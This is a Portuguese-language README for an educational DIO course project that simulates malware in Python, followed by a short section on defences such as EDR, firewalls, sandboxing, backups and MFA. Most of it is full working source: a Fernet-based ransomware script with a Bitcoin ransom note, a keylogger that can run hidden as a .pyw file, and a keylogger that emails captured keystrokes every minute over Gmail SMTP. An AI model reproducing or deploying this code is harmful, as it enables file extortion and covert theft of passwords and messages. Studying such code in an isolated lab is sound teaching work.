# Simulando um Malware de Captura de Dados Simples em Python e Aprendendo a se Proteger

Projeto prático desenvolvido para o desafio da **DIO (Digital Innovation One)** com o objetivo de implementar, experimentar e documentar, em um ambiente 100% controlado e educacional, o funcionamento de ameaças simuladas em Python (**Ransomware** e **Keylogger**) e as principais estratégias de defesa contra esses ataques.

> **Aviso ético e de escopo:** todo o experimento foi executado exclusivamente em ambiente local controlado, com arquivos fictícios de teste (`teste_files/`) e conta de demonstração. Não utilize estes códigos fora de laboratório autorizado.

---

## Objetivos de Aprendizagem

- Compreender o funcionamento prático de **Ransomware** e **Keylogger**;
- Identificar como esses malwares exploram vulnerabilidades técnicas e brechas humanas;
- Programar scripts simples em Python simulando ataques reais em ambiente controlado;
- Refletir sobre estratégias de defesa, detecção e prevenção contra malwares;
- Documentar os experimentos e utilizar o GitHub como portfólio técnico.

---

## Estrutura do Repositório

```text
simulador-malware-python/
├── README.md
├── imagens/
│   ├── 01-ransomware-antes-dados.png
│   ├── 02-ransomware-antes-senhas.png
│   ├── 03-ransomware-execucao.png
│   ├── 04-ransomware-criptografado-dados.png
│   ├── 05-ransomware-criptografado-senhas.png
│   ├── 06-ransomware-chave-gerada.png
│   ├── 07-ransomware-nota-resgate.png
│   ├── 08-ransomware-descriptografia-terminal.png
│   ├── 09-ransomware-restaurado-dados.png
│   ├── 10-ransomware-restaurado-senhas.png
│   ├── 11-keylogger-execucao-py.png
│   ├── 12-keylogger-bloco-notas-log.png
│   ├── 13-keylogger-execucao-pyw.png
│   ├── 14-keylogger-web-log.png
│   ├── 15-keylogger-whatsapp-web.png
│   ├── 16-keylogger-email-recebido.png
│   └── 17-keylogger-bloco-notas-email.png
├── ransomware/
│   ├── ransoware.py
│   └── descriptografar.py
└── keylogger/
    ├── keylogger_local.py
    └── keylogger_email.py
```

---

## Como Executar em Ambiente de Laboratório

1. Crie e ative um ambiente virtual em uma máquina isolada (VM ou sandbox):
   ```bash
   python -m venv venv
   # Windows:
   venv\Scripts\activate
   # Linux/macOS:
   source venv/bin/activate
   ```
2. Instale as bibliotecas necessárias:
   ```bash
   pip install cryptography pynput
   ```
3. Prepare a pasta `teste_files/` com arquivos fictícios antes de executar os scripts.

---

## Parte 1 — Ransomware Simulado (`Fernet` / `cryptography`)

Nesta etapa, foi simulado o sequestro de dados por meio de criptografia simétrica com a biblioteca `cryptography` (`Fernet`), gerando uma chave única, cifrando arquivos de teste e criando uma nota de resgate. Em seguida, o processo foi revertido com o script de descriptografia.

### Arquivos de teste (antes da execução)
- `teste_files/dados_confidenciais.txt`
- `teste_files/senhas.txt`

![Dados antes da execução](imagens/01-ransomware-antes-dados.png)
![Senhas antes da execução](imagens/02-ransomware-antes-senhas.png)

### Execução, criptografia e nota de resgate
O script gera a chave simétrica (`chave.key`), percorre o diretório alvo criptografando os arquivos e grava a mensagem simulada (`LEIA ISSO.txt`).

![Execução do Ransomware](imagens/03-ransomware-execucao.png)
![Dados criptografados](imagens/04-ransomware-criptografado-dados.png)
![Senhas criptografadas](imagens/05-ransomware-criptografado-senhas.png)
![Chave gerada](imagens/06-ransomware-chave-gerada.png)
![Nota de resgate simulada](imagens/07-ransomware-nota-resgate.png)

### Recuperação (descriptografia)
Utilizando a chave gerada no laboratório (`chave.key`), o script de descriptografia restaura o conteúdo original dos arquivos.

![Terminal durante descriptografia](imagens/08-ransomware-descriptografia-terminal.png)
![Dados restaurados](imagens/09-ransomware-restaurado-dados.png)
![Senhas restauradas](imagens/10-ransomware-restaurado-senhas.png)

### Observações técnicas do laboratório
- **Divergência de diretório:** durante os testes, observou-se que o script de criptografia referenciava `test_files`, enquanto o diretório real do laboratório era `teste_files` (mesmo nome utilizado no script de descriptografia). O alinhamento dos caminhos é essencial para evitar falhas de execução.
- **Encoding da nota:** o uso de `open("LEIA ISSO.txt", "w")` sem `encoding="utf-8"` causou caracteres de substituição ao abrir o arquivo em editores configurados para UTF-8, corrigido ao explicitar a codificação.

### Códigos (`ransoware.py` e `descriptografar.py`)

#### `ransoware.py`
```python
from cryptography.fernet import Fernet
import os

# 1. Gerar uma chave de criptografia e salvar
def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

# 2. Carregar a chave salva
def carregar_chave():
    return open("chave.key", "rb").read()

# 3. Criptografar um único arquivo
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)

# 4. Encontrar arquivos para criptografar
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

# 5. Mensagem de resgate
def criar_mensagem_resgate():
    with open("LEIA ISSO.txt", "w", encoding="utf-8") as f:
        f.write("Seus arquivos foram criptografados!\n")
        f.write("Envie 1 Bitcoin para o endereço X e envie o comprovante!\n")
        f.write("Depois disso, enviaremos a chave para você recuperar seus dados.\n")

# 6. Execução principal
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("teste_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Ransomware executado! Arquivos criptografados!")

if __name__ == "__main__":
    main()
```

#### `descriptografar.py`
```python
from cryptography.fernet import Fernet
import os

def carregar_chave():
    return open("chave.key", "rb").read()

def descriptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_descriptografados = f.decrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_descriptografados)

def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

def main():
    chave = carregar_chave()
    arquivos = encontrar_arquivos("teste_files")
    for arquivo in arquivos:
        descriptografar_arquivo(arquivo, chave)
    print("Arquivos restaurados com sucesso!")

if __name__ == "__main__":
    main()
```

---

## Parte 2 — Keylogger Simulado (`pynput` e Exfiltração por E-mail)

Nesta etapa, foi desenvolvido um capturador de teclas com a biblioteca `pynput`, evoluindo de um registro local visível para uma execução mais furtiva em segundo plano e com envio automatizado dos dados via protocolo SMTP (`smtplib`).

### Captura local e execução furtiva (`keylogger_local.py`)
O script intercepta eventos de teclado e armazena os caracteres em `log.txt`. Para demonstrar como ameaças ocultam sua presença do usuário comum, testou-se tanto a execução padrão (`.py`, com janela de terminal) quanto a extensão `.pyw` no Windows, que roda em segundo plano sem exibir console.

![Execução do keylogger (.py)](imagens/11-keylogger-execucao-py.png)
![Log registrado no Bloco de Notas](imagens/12-keylogger-bloco-notas-log.png)
![Execução em segundo plano (.pyw)](imagens/13-keylogger-execucao-pyw.png)
![Captura em navegação web](imagens/14-keylogger-web-log.png)
![Captura no WhatsApp Web](imagens/15-keylogger-whatsapp-web.png)

### Envio automático por e-mail (`keylogger_email.py`)
Para simular a exfiltração remota de dados, o script armazena as teclas em memória e utiliza `smtplib` e `Timer` para disparar relatórios periódicos a uma conta de e-mail de demonstração.

![E-mail recebido no laboratório](imagens/16-keylogger-email-recebido.png)
![Conteúdo do log enviado por e-mail](imagens/17-keylogger-bloco-notas-email.png)

### Códigos (`keylogger_local.py` e `keylogger_email.py`)

#### `keylogger_local.py`
```python
from pynput import keyboard

IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd
}

def on_press(key):
    try:
        with open("log.txt", "a", encoding="utf-8") as f:
            f.write(key.char)
    except AttributeError:
        with open("log.txt", "a", encoding="utf-8") as f:
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.backspace:
                f.write(" [BACKSPACE] ")
            elif key == keyboard.Key.esc:
                f.write(" [ESC] ")
            elif key in IGNORAR:
                pass
            else:
                f.write(f"[{key}]")

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
```

#### `keylogger_email.py`
```python
from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

log = ""

# Configurações de e-mail (usar credenciais de laboratório / senha de app)
EMAIL_ORIGEM = "seu_email_teste@gmail.com"
EMAIL_DESTINO = "seu_email_teste@gmail.com"
SENHA_EMAIL = "sua_senha_de_app"

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['SUBJECT'] = "Dados capturados pelo keylogger (Lab)"
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO
        try:
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print("Erro ao enviar:", e)
        log = ""
    Timer(60, enviar_email).start()

def on_press(key):
    global log
    try:
        log += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.backspace:
            log += " [BACKSPACE] "
        else:
            pass

enviar_email()
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
```

---

## Parte 3 — Reflexão sobre Defesa, Prevenção e Resposta

A execução prática evidencia que grande parte dos ataques bem-sucedidos combina técnicas simples de automação com falhas humanas (como engenharia social e execução de arquivos não verificados). Abaixo estão os pilares essenciais para mitigar esse tipo de ameaça:

### 1. Antivírus e EDR (Detecção e Resposta de Endpoint)
- Soluções modernas monitoram o **comportamento** dos processos além das assinaturas tradicionais.
- Alterações rápidas e em massa em arquivos (típicas de ransomware) ou a criação de *hooks* globais de captura de teclado (típicos de keyloggers) disparam bloqueios preventivos e alertas.

### 2. Firewall e Monitoramento de Rede
- Um firewall bem configurado restringe conexões de saída não autorizadas, bloqueando tentativas de exfiltração via SMTP (`porta 587/465`) ou HTTP feitas por processos suspeitos como `pythonw.exe`.
- O monitoramento de tráfego permite identificar envios periódicos e anômalos de dados.

### 3. Sandboxing e Isolamento
- Executar arquivos desconhecidos ou suspeitos em ambientes isolados (**sandboxes** ou máquinas virtuais sem acesso à rede principal) impede que scripts maliciosos afetem arquivos reais ou roubem credenciais do sistema hospedeiro.

### 4. Conscientização do Usuário e Boas Práticas
- **Fator humano:** a maioria dos malwares depende que o usuário execute um anexo malicioso, clique em links de *phishing* ou desative alertas de segurança.
- **Backups (Regra 3-2-1):** manter cópias de segurança desconectadas da rede neutraliza o impacto financeiro e operacional de um ransomware.
- **Autenticação Multifator (MFA) e Princípio do Menor Privilégio:** mesmo que um keylogger capture uma senha, o MFA bloqueia o acesso indevido, enquanto contas sem privilégios administrativos limitam o alcance do ataque no sistema.

---

## Referências e Documentações

- [Python — Documentação Oficial](https://docs.python.org/3/)
- [Cryptography (Fernet) — Documentação](https://cryptography.io/en/latest/fernet/)
- [pynput — Documentação Oficial](https://pynput.readthedocs.io/en/latest/)
- [smtplib — Envio de E-mails com Python](https://docs.python.org/3/library/smtplib.html)
